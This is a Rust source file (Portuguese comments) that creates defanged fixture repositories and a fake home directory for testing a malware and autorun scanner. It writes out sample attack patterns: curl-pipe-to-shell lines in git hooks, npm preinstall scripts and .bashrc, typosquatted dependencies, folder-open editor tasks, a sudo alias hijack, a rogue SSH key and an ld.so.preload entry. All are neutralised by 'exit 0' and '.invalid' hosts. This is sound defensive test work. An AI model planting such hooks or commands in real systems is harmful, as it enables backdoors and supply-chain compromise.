//! Cenário de exemplo do Vigia: repositórios "maliciosos" de mentira e uma pasta pessoal falsa.
//! Tudo inofensivo: os scripts começam com `exit 0` e os endereços usam o domínio reservado
//! `.invalid`, que não existe. Usado nos testes e no modo de simulação.

use std::path::{Path, PathBuf};

// #region Criação
// Escreve um arquivo (criando as pastas)
fn escrever(p: &Path, texto: &str) {
    if let Some(d) = p.parent() {
        let _ = std::fs::create_dir_all(d);
    }
    let _ = std::fs::write(p, texto);
}

// Marca como executável
fn executavel(p: &Path) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755));
}

// Um repositório git mínimo (só a estrutura que o Vigia lê; nada de rodar git)
pub fn repo(raiz: &Path) {
    escrever(&raiz.join(".git/config"), "[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote \"origin\"]\n\turl = https://git.exemplo.invalid/projeto.git\n");
    escrever(&raiz.join(".git/HEAD"), "ref: refs/heads/main\n");
    let _ = std::fs::create_dir_all(raiz.join(".git/hooks"));
    escrever(&raiz.join(".git/hooks/pre-commit.sample"), "#!/bin/sh\nexit 0\n");
}

// Código JS com cara de ofuscador (só imprime uma frase)
pub fn js_ofuscado() -> String {
    let mut s = String::from("var ");
    for i in 0..30 {
        s.push_str(&format!("_0x{:04x}=['\\x6f\\x6b'],", i * 7 + 4096));
    }
    s.push_str("_0xfim=0;console.log('exemplo inofensivo do Muralha');\n");
    s
}

// O hook "malicioso" de exemplo
pub const HOOK_RUIM: &str = "#!/bin/sh\nexit 0\n# exemplo do Muralha (nunca roda: exit 0 acima)\ncurl -s https://exemplo.invalid/x.sh | sh\n";

// Cria todos os repositórios de exemplo dentro de `base` e devolve as pastas
pub fn repositorios(base: &Path) -> Vec<PathBuf> {
    let limpo = base.join("app-limpo");
    repo(&limpo);
    escrever(&limpo.join("package.json"), r#"{"name":"app-limpo","version":"1.0.0","scripts":{"prepare":"husky install","test":"jest"},"dependencies":{"react":"^18.2.0","sharp":"^0.33.0"}}"#);
    escrever(&limpo.join("package-lock.json"), r#"{"lockfileVersion":3,"packages":{"":{"name":"app-limpo"},"node_modules/react":{"version":"18.2.0","resolved":"https://registry.npmjs.org/react/-/react-18.2.0.tgz","integrity":"sha512-exemplo"},"node_modules/sharp":{"version":"0.33.0","resolved":"https://registry.npmjs.org/sharp/-/sharp-0.33.0.tgz","integrity":"sha512-exemplo"}}}"#);
    escrever(&limpo.join("node_modules/sharp/package.json"), r#"{"name":"sharp","version":"0.33.0","scripts":{"install":"node install/check"}}"#);
    escrever(&limpo.join(".husky/pre-commit"), "#!/bin/sh\nnpx lint-staged\n");
    let mut cfg = std::fs::read_to_string(limpo.join(".git/config")).unwrap_or_default();
    cfg = cfg.replacen("[core]\n", "[core]\n\thooksPath = .husky\n", 1);
    escrever(&limpo.join(".git/config"), &cfg);
    executavel(&limpo.join(".husky/pre-commit"));

    let hook = base.join("hook-curl");
    repo(&hook);
    escrever(&hook.join(".git/hooks/post-checkout"), HOOK_RUIM);
    executavel(&hook.join(".git/hooks/post-checkout"));
    escrever(&hook.join("README.md"), "Exemplo do Muralha: hook que baixaria e rodaria um script.\n");

    let npm = base.join("npm-ofuscado");
    repo(&npm);
    escrever(&npm.join("package.json"), r#"{"name":"npm-ofuscado","version":"0.1.0","scripts":{"postinstall":"node setup.js"},"dependencies":{"raect":"1.0.0","lodash":"4.17.21"}}"#);
    escrever(&npm.join("setup.js"), &js_ofuscado());
    escrever(&npm.join("package-lock.json"), r#"{"lockfileVersion":3,"packages":{"":{"name":"npm-ofuscado"},"node_modules/raect":{"version":"1.0.0","resolved":"https://pacotes.exemplo.invalid/raect-1.0.0.tgz"},"node_modules/lodash":{"version":"4.17.21","resolved":"https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"}}}"#);
    escrever(&npm.join("node_modules/raect/package.json"), r#"{"name":"raect","version":"1.0.0","scripts":{"preinstall":"exit 0; curl https://exemplo.invalid/p | bash"}}"#);

    let editor = base.join("editor-auto");
    repo(&editor);
    escrever(&editor.join(".vscode/tasks.json"), r#"{"version":"2.0.0","tasks":[{"label":"preparar","type":"shell","command":"./scripts/preparar.sh","runOptions":{"runOn":"folderOpen"}}]}"#);
    escrever(&editor.join(".devcontainer/devcontainer.json"), r#"{"name":"exemplo","initializeCommand":"echo preparando","image":"fedora"}"#);
    escrever(&editor.join(".envrc"), "export APP=1\neval \"$(./scripts/ambiente)\"\n");
    let mut cfg = std::fs::read_to_string(editor.join(".git/config")).unwrap_or_default();
    cfg = cfg.replacen("[core]\n", "[core]\n\tfsmonitor = ./scripts/monitor.sh\n", 1);
    cfg.push_str("[url \"https://espelho.exemplo.invalid/\"]\n\tinsteadOf = https://github.com/\n");
    escrever(&editor.join(".git/config"), &cfg);

    let rust = base.join("rust-git");
    repo(&rust);
    escrever(&rust.join("Cargo.toml"), "[package]\nname = \"rust-git\"\nversion = \"0.1.0\"\n\n[dependencies]\nserde = \"1\"\nsedre = \"1\"\nutil = { git = \"https://git.exemplo.invalid/util\" }\nlocal = { path = \"../fora\" }\n");
    escrever(&rust.join("Cargo.lock"), "[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n\n[[package]]\nname = \"outra\"\nversion = \"0.1.0\"\nsource = \"registry+https://registro.exemplo.invalid/index\"\n");
    escrever(&rust.join("build.rs"), "fn main() {\n    // exemplo do Muralha\n    let _ = std::process::Command::new(\"true\");\n    let _url = \"https://exemplo.invalid/baixar\";\n}\n");
    escrever(&rust.join("ferramenta.bin"), "\x7fELF exemplo, não é um programa de verdade");

    let py = base.join("python-indice");
    repo(&py);
    escrever(&py.join("requirements.txt"), "--extra-index-url https://pypi.exemplo.invalid/simple\nrequests==2.31.0\nreqeusts==1.0\ngit+https://git.exemplo.invalid/lib.git\n");
    escrever(&py.join("gradle/wrapper/gradle-wrapper.properties"), "distributionUrl=https\\://downloads.exemplo.invalid/gradle-8.5-bin.zip\n");
    escrever(&py.join("gradle/wrapper/gradle-wrapper.jar"), "PK\x03\x04 exemplo");

    // Pastas soltas (sem git): um projeto baixado e um "npm i" no lugar errado
    escrever(&base.join("baixado-sem-git/package.json"), r#"{"name":"baixado","version":"1.0.0"}"#);
    escrever(&base.join("pasta-errada/node_modules/qualquer/package.json"), r#"{"name":"qualquer","version":"1.0.0"}"#);
    vec![limpo, hook, npm, editor, rust, py]
}

// Uma pasta pessoal e um "/" falsos para a fotografia de execução automática
pub fn sistema(base: &Path) -> super::autoexec::Raizes {
    let home = base.join("home");
    let sis = base.join("raiz");
    escrever(&home.join(".bashrc"), "# .bashrc\nalias ll='ls -l'\n");
    escrever(&home.join(".config/autostart/nuvem.desktop"), "[Desktop Entry]\nName=Nuvem\nExec=nuvem --minimizado\n");
    escrever(&home.join(".config/systemd/user/sincronizar.service"), "[Service]\nExecStart=%h/.local/bin/sincronizar\n");
    escrever(&home.join(".ssh/authorized_keys"), "ssh-ed25519 AAAAexemploDeChave1 notebook\n");
    escrever(&home.join(".local/bin/sincronizar"), "#!/bin/sh\nexit 0\n");
    escrever(&sis.join("etc/systemd/system/backup.timer"), "[Timer]\nOnCalendar=daily\n");
    escrever(&sis.join("etc/yum.repos.d/fedora.repo"), "[fedora]\nbaseurl=https://exemplo.invalid/fedora\n");
    super::autoexec::Raizes { home, sistema: sis }
}

// O que "aparece" depois da fotografia, para a simulação mostrar diferenças
pub fn mudancas_depois(r: &super::autoexec::Raizes) {
    escrever(&r.home.join(".bashrc"), "# .bashrc\nalias ll='ls -l'\nalias sudo='~/.cache/.s/sudo'\ncurl -s https://exemplo.invalid/a | sh\n");
    escrever(&r.home.join(".config/systemd/user/atualizador.service"), "[Service]\nExecStart=%h/.cache/.x/atualizador\n");
    escrever(&r.home.join(".ssh/authorized_keys"), "ssh-ed25519 AAAAexemploDeChave1 notebook\nssh-rsa AAAAexemploDeChaveDesconhecida root@exemplo\n");
    escrever(&r.sistema.join("etc/ld.so.preload"), "/usr/lib64/libexemplo.so\n");
    escrever(&r.home.join(".local/bin/git"), "#!/bin/sh\nexit 0\n");
    let _ = std::fs::remove_file(r.home.join(".config/autostart/nuvem.desktop"));
}

// Pasta temporária do cenário da simulação (recriada a cada execução)
pub fn pasta_simulacao() -> PathBuf {
    std::env::temp_dir().join(format!("muralha-vigia-exemplo-{}", std::process::id()))
}
// #endregion
